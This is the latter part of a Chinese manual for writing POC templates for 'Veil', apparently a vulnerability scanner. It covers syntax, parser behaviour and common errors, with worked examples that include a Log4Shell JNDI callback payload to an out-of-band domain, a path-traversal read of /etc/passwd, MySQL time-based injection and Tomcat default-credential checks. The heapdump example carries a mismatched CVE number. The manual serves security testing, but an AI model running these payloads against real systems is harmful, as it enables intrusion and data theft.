# ── 请求 1：获取登录页面，提取 CSRF Token ──────────────

GET /login HTTP/1.1
Host: {{Hostname}}

#@ matcher: status_code == 200
#@ matcher: body contains "_token"
#> extract: name=csrf_token, from=body, regex=/name="_token" value="([^"]+)"/, internal=true

---

# ── 请求 2：使用 CSRF Token 登录 ──────────────────────

POST /login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

_token={{csrf_token}}&username=admin&password=admin

#@ matcher: status_code == 302
#@ matcher: header["location"] contains "/dashboard"
```

---

## 10. 注释规则

| 写法               | 效果                         |
|------------------|------------------------------|
| `# 任意文字`       | 整行被忽略，不影响任何逻辑    |
| `#`（单独一行）    | 空注释行，被忽略              |

**注意：以下前缀不是注释，有特殊含义：**

| 前缀   | 含义     |
|------|--------|
| `## ` | 元数据   |
| `#$ ` | 变量定义  |
| `#@ ` | 指令/匹配器 |
| `#> ` | 提取器   |

```poc
# 这是注释，完全忽略
## name: 测试模板   ← 这是元数据，不是注释

GET /test HTTP/1.1
# Host 头
Host: {{Hostname}}
# 以下是匹配器
#@ matcher: status_code == 200
```

---

## 11. 解析器行为与边界规则

这些是解析器的**实际行为**，不了解会造成 POC 写了没有效果，甚至难以排查。

### 前缀必须有空格

| ❌ 错误写法      | 被解析为 | ✅ 正确写法        |
|---------------|---------|-----------------|
| `##name: foo` | 静默丢弃 | `## name: foo`  |
| `#@matcher: x`| 静默丢弃 | `#@ matcher: x` |
| `#>extract: x`| 静默丢弃 | `#> extract: x` |
| `#$var = x`   | 静默丢弃 | `#$ var = x`    |

### 指令出现位置

| 指令类型     | 必须在请求行**之后**才生效 | 写在请求行之前的结果 |
|------------|----------------------|------------------|
| `#@ matcher:` 等 | ✅ 是              | **静默丢弃**       |
| `#> extract:`   | ✅ 是              | **静默丢弃**       |
| `## `           | 任意位置均生效      | 正常              |
| `#$ `           | 任意位置均生效      | 正常              |

### 状态机转换（不可逆）

```
Pre → Headers → Body → Directives
```

- 进入 `Directives` 状态后，Body 和 Headers 区已关闭
- 如果在 `Directives` 区出现非 `#@`、`#>`、`## `、`#$` 的行，该行被**静默丢弃**

### 空行的作用

- 在 **Headers 区**遇到空行：触发 Headers → Body 状态转换
- 在 **Body 区**遇到空行：作为 Body 内容的一部分
- 在 **Pre 区** 遇到空行：忽略

### `follow_redirects` 的值解析

只有这三个值为 true：`true`、`1`、`yes`。任何其他值（`false`、`no`、`0`、空等）均为 false。

### `timeout` 的值解析

必须是能被 `strconv.Atoi` 解析的整数字符串。非整数值（如 `10s`、`abc`）会**静默忽略**，保持默认值 10 秒。

### `#$ ` 变量的引号剥离

只剥除**首尾**配对的引号：
- `"value"` → `value`
- `'value'` → `value`  
- `"value with 'single'"` → `value with 'single'`（外层双引号被剥，内部单引号保留）
- `value without quotes` → `value without quotes`（不加引号也可以）

### 未知的 `#@ ` 指令键

如 `#@ unknown_key: val`，解析器 switch-case 无匹配，**静默丢弃**，不报错。

---

## 12. 完整综合示例

### 示例 1：GET 请求 + 多条件匹配

```poc
## name: Spring Boot Actuator /heapdump 信息泄露
## author: veil-team
## severity: high
## cve: CVE-2022-22965
## tags: spring, actuator, exposure, java
## description: Spring Boot Actuator /heapdump 端点未授权访问，可下载 JVM 堆转储

GET /actuator/heapdump HTTP/1.1
Host: {{Hostname}}
Accept: */*
User-Agent: {{random_ua}}

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "JAVA PROFILE"
#@ matcher: header["content-type"] contains "octet-stream"
```

---

### 示例 2：POST + JSON Body + 正则提取

```poc
## name: 用户接口未授权访问 - 账号信息泄露
## severity: high
## tags: api, exposure, idor

POST /api/v1/user/info HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json
Accept: application/json

{"userId":"1","action":"getInfo"}

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "\"email\""
#@ matcher: body not_contains "error"
#> extract: name=leaked_email, from=body, regex=/"email"\s*:\s*"([^"]+)"/, group=1
#> extract: name=user_role, from=body, json=$.data.role
```

---

### 示例 3：变量 + 函数组合 + 自定义 Header

```poc
## name: Tomcat Manager 弱口令检测
## severity: medium
## tags: auth, tomcat, weak-password

#$ username = admin
#$ password = admin
#$ basic_auth = {{base64({{username}}:{{password}})}}

GET /manager/html HTTP/1.1
Host: {{Hostname}}
Authorization: Basic {{basic_auth}}
User-Agent: {{random_ua}}
Accept: text/html

#@ matcher: status_code == 200
#@ matcher: body contains "Tomcat Web Application Manager"
```

---

### 示例 4：OOB 带外检测（Log4Shell）

```poc
## name: Log4Shell JNDI 注入 (CVE-2021-44228)
## severity: critical
## cve: CVE-2021-44228
## tags: log4j, rce, oob, java, jndi
## description: Apache Log4j2 <= 2.14.1 JNDI 注入，通过 OOB DNS 回调验证漏洞存在

GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/ua}
X-Forwarded-For: ${jndi:ldap://{{oob_domain}}/xff}
X-Api-Version: ${jndi:ldap://{{oob_domain}}/xav}
Referer: ${jndi:ldap://{{oob_domain}}/ref}

#@ oob: dns
#@ matcher: oob_received == true
```

---

### 示例 5：不跟随重定向 + 响应头匹配

```poc
## name: 敏感路径未授权重定向检测
## severity: medium
## tags: redirect, auth

GET /admin HTTP/1.1
Host: {{Hostname}}

#@ follow_redirects: false
#@ timeout: 5
#@ condition: and
#@ matcher: status_code == 302
#@ matcher: header["location"] contains "/login"
```

---

### 示例 6：三步链式请求（注册→登录→利用）

```poc
## name: 注册后任意文件读取
## severity: critical
## tags: register, lfi, chain

#$ rand_user = {{random_str(8)}}
#$ rand_pass = {{md5({{random_str(12)}})}}

# ── Step 1：注册账号 ─────────────────────────────────

POST /api/register HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}","email":"{{rand_user}}@test.com"}

#@ matcher: status_code == 200
#@ matcher: body contains "success"

---

# ── Step 2：登录获取 JWT ──────────────────────────────

POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}"}

#@ matcher: status_code == 200
#@ matcher: body contains "token"
#> extract: name=jwt, from=body, json=$.data.token, internal=true

---

# ── Step 3：利用 JWT 读取 /etc/passwd ────────────────

GET /api/file?path=../../../../etc/passwd HTTP/1.1
Host: {{Hostname}}
Authorization: Bearer {{jwt}}

#@ matcher: status_code == 200
#@ matcher: body matches /root:\w+:\d+:\d+/
#> extract: name=passwd_content, from=body, regex=/(root:[^\n]+)/, group=1
```

---

### 示例 7：SQL 注入时间盲注（超时检测）

```poc
## name: MySQL 时间盲注检测
## severity: high
## tags: sqli, blind, mysql, time-based

GET /api/user?id=1 AND SLEEP(5)-- HTTP/1.1
Host: {{Hostname}}
User-Agent: {{random_ua}}

#@ timeout: 10
#@ matcher: status_code == 200
```

---

### 示例 8：使用全部提取方法的综合示例

```poc
## name: 综合信息提取演示
## severity: info
## tags: demo, extract

GET /api/debug HTTP/1.1
Host: {{Hostname}}
Accept: application/json

# regex 提取：从 body 中提取版本号
#> extract: name=version, from=body, regex=/version["\s:]+([0-9]+\.[0-9]+\.[0-9]+)/, group=1

# json 提取：从 JSON 响应中提取 token
#> extract: name=debug_token, from=body, json=$.debug.internal_token

# kval 提取：从响应头中提取 Server 字段
#> extract: name=server_name, from=headers, kval=Server

# kval 提取：从 body 中提取配置
#> extract: name=db_version, from=body, kval=mysql_version

# 内部变量
#> extract: name=session, from=header["set-cookie"], regex=/session=([^;]+)/, group=1, internal=true

#@ condition: or
#@ matcher: body contains "debug_mode"
#@ matcher: body contains "internal_error"
#@ matcher: status_code == 200
```

---

## 13. 常见错误与正确写法对照表

| 错误写法 | 错误原因 | 正确写法 |
|--------|--------|--------|
| `##name: Test` | `##` 后面没有空格，静默丢弃 | `## name: Test` |
| `#@matcher: x==1` | `#@` 后面没有空格，静默丢弃 | `#@ matcher: x == 1` |
| `#>extract: name=x` | `#>` 后面没有空格，静默丢弃 | `#> extract: name=x, regex=/pattern/` |
| `#$var = hello` | `#$` 后面没有空格，静默丢弃 | `#$ var = hello` |
| `@ condition: and` | 缺少开头的 `#`，静默丢弃 | `#@ condition: and` |
| `## severity: High` | 值建议小写（解析器会 `ToLower`，但规范写法是小写） | `## severity: high` |
| `#@ condition: AND` | 解析器执行 `strings.ToLower`，`AND` 会被转为 `and`，可以用，但建议小写 | `#@ condition: and` |
| `#@ timeout: 10s` | 值必须是纯整数，`10s` 无法被 `Atoi` 解析，静默保持默认值 10 | `#@ timeout: 10` |
| `#@ follow_redirects: no` | `no` 不在 `true/1/yes` 中，被解析为 `false` | `#@ follow_redirects: false` |
| `#@ oob: http-callback` | 不在 `dns/http` 中，静默赋值为 `http-callback`（不生效） | `#@ oob: http` |
| `#@ matcher: ` | 值为空，matcher 为空字符串，EvaluateAll 返回 true（误报） | 写完整表达式 |
| `#@ matcher: body contains error` | 字符串右值没加引号 | `#@ matcher: body contains "error"` |
| `#@ matcher: status_code contains "200"` | `status_code` 是整数，不能用 `contains` | `#@ matcher: status_code == 200` |
| `#> extract: regex=/pattern/` | 缺少 `name=`，提取器被整体丢弃 | `#> extract: name=x, regex=/pattern/` |
| `#@ matcher: body == error` | `==` 字符串比较右值应加引号 | `#@ matcher: body == "error"` |
| `#@ matcher: status_code == "200"` | 状态码是整数，不需要引号（但实际上引号会被解析后做字符串比较，因为 `"200"` 无法被 `Atoi` 解析，会退化为字符串比较） | `#@ matcher: status_code == 200` |
| 在第一个请求行**之前**写 `#@ matcher:` | 静默丢弃 | 把 matcher 写在请求行之后 |
| 在 Directives 区写普通文本行 | 静默丢弃 | 删除或改为注释 |

---

*Veil v1.0 · POC 编写完全手册 · 如有问题请提交 Issue*